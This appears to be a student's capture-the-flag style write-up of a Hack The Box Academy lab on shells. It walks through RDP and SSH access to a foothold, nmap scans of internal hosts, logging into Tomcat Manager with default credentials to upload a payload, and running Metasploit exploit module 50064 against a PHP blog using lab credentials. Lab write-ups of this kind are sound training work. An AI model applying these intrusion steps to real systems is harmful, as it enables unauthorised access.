# What we know

![[Screenshot 2026-12-08 at 1.11.21 AM.png]]![[Screenshot 2026-12-08 at 1.12.15 AM.png]]

# Summary
- 3 Hosts
- Each different IP
- Each got different vector to attack

---
# Question 1

- Start with RDP the foothold first. 

```bash
xfreerdp3 /v:10.129.244.10 /u:htb-student /p:HTB_@cademy_stdnt!  
```

- The problem with RDP is its a bit laggy. So we can try start a SSH in the foothold machine and then connect it with our attack machine. 

### Connect through SSH
```bash
# Inside the foothold
# The password the same like rdp 
systemctl start ssh

# Our attack machine
ssh htb-student@10.129.244.10
```

- Once connected, we recon with [[Nmap]]

```bash
nmap -sC -sV 172.16.1.11

# Example Output

PORT     STATE SERVICE       VERSION
80/tcp   open  http          Microsoft IIS httpd 10.0
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-title: Inlanefreight Server Status
|_http-server-header: Microsoft-IIS/10.0
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds  Windows Server 2019 Standard 17763 microsoft-ds
515/tcp  open  printer       Microsoft lpd
1801/tcp open  msmq?
2103/tcp open  msrpc         Microsoft Windows RPC
2105/tcp open  msrpc         Microsoft Windows RPC
2107/tcp open  msrpc         Microsoft Windows RPC
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=shells-winsvr
| Not valid before: 2026-12-06T17:10:26
|_Not valid after:  2027-06-07T17:10:26
|_ssl-date: 2026-12-07T17:19:46+00:00; +57s from scanner time.
| rdp-ntlm-info: 
|   Target_Name: SHELLS-WINSVR
|   NetBIOS_Domain_Name: SHELLS-WINSVR
|   NetBIOS_Computer_Name: SHELLS-WINSVR
|   DNS_Domain_Name: shells-winsvr
|   DNS_Computer_Name: shells-winsvr
|   Product_Version: 10.0.17763
|_  System_Time: 2026-12-07T17:19:40+00:00
8080/tcp open  http          Apache Tomcat 10.0.11
|_http-title: Apache Tomcat/10.0.11
|_http-favicon: Apache Tomcat
|_http-open-proxy: Proxy might be redirecting requests
Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: 1h36m56s, deviation: 3h34m39s, median: 56s
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb2-time: 
|   date: 2026-12-07T17:19:40
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
| smb-os-discovery: 
|   OS: Windows Server 2019 Standard 17763 (Windows Server 2019 Standard 6.3)
|   Computer name: shells-winsvr
|   NetBIOS computer name: SHELLS-WINSVR\x00
|   Workgroup: WORKGROUP\x00
|_  System time: 2026-12-07T09:19:40-08:00
|_nbstat: NetBIOS name: SHELLS-WINSVR, NetBIOS user: <unknown>, NetBIOS MAC: a2:de:ad:24:7d:fd (unknown)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 60.59 seconds

```

---
# Question 2

- Visit the webpage with firefox from the foothold machine

```bash
firefox & 

http://172.16.1.11:8080
```

![[Screenshot 2026-12-09 at 2.59.41 PM.png]]

- Now when you click the Manager App. The webpage will ask for credentials.
- The webpage itself looks like newly installed. We can try our luck with Apache Tomcat default creds.
- [Default creds Apache Tomcat](https://gist.github.com/0xRar/70aae102af56495b7be51486d363c4bd) 

![[Screenshot 2026-12-09 at 3.09.24 PM.png]]

- Once we in. Scroll down and we noticed a place for us to upload our payload.
- A quick google on what language Apache Tomcat is written with will help us to decide what kind of payload we need to craft


---
# Question 3
- Now we going to host 2
- Start with recon for host 2

```bash
nmap -sC -sV blog.inlanefreight.local

# Example Output
Starting Nmap 7.92 ( https://nmap.org ) at 2026-12-09 08:14 EST
Nmap scan report for blog.inlanefreight.local (172.16.1.12)
Host is up (0.040s latency).
Not shown: 998 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 f6:21:98:29:95:4c:a4:c2:21:7e:0e:a4:70:10:8e:25 (RSA)
|   256 6c:c2:2c:1d:16:c2:97:04:d5:57:0b:1e:b7:56:82:af (ECDSA)
|_  256 2f:8a:a4:79:21:1a:11:df:ec:28:68:c2:ff:99:2b:9a (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
| http-robots.txt: 1 disallowed entry 
|_/
|_http-title: Inlanefreight Gabber
|_http-server-header: Apache/2.4.41 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel


```

---
# Question 4
- Once we recon lets visit the webpage 
- http://blog.inlanefreight.local
- Try scroll down a bit we discover that the blog page is vulnerable with 50064
- A quick google of it we discover it was written in PHP

![[Screenshot 2026-12-09 at 9.20.12 PM.png]]

---
# Question 5 
- From our attacker machine. We start msfconsole and use 50064.rb

```bash
msfconsole

use 50064.rb
show options

msf6 exploit(50064) > set RHOSTS 172.16.1.12
RHOSTS => 172.16.1.12
msf6 exploit(50064) > set USERNAME admin
USERNAME => admin
msf6 exploit(50064) > set PASSWORD admin123!@#
PASSWORD => admin123!@#
msf6 exploit(50064) > set VHOST blog.inlanefreight.htb
VHOST => blog.inlanefreight.htb
msf6 exploit(50064) > run
```

- You can get all these credentials from hint